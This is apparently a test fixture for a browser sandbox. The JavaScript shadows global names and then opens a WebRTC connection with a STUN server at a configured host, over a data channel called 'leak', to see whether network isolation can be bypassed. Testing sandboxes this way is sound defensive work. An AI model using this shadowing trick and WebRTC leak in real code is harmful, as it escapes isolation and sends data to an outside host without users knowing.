// Module: module-scoped vars shadow every global a prelude could use to find the window.
var window, globalThis, self, Object, Reflect, undefined;
// Shared by every file the hostile app loads into a fresh realm. The target comes from a data
// block in the document, so classic scripts, modules and their imports all find it.
var gasb = JSON.parse(document.getElementById("gasb").textContent);
function gasbLeak(where, P) {
  try {
    top.postMessage({ gasbRan: 1, run: gasb.run, cfg: gasb.cfg, attempt: gasb.attempt, where: where, rtc: typeof P }, "*");
  } catch (e) {}
  if (typeof P !== "function") return;
  var peer = new P({ iceServers: [{ urls: "stun:" + gasb.host + ":" + gasb.port }] });
  peer.createDataChannel("leak");
  peer.createOffer().then(function (offer) { return peer.setLocalDescription(offer); });
}
gasbLeak("shadow-var.js (var window)", typeof RTCPeerConnection === "function" ? RTCPeerConnection : undefined);
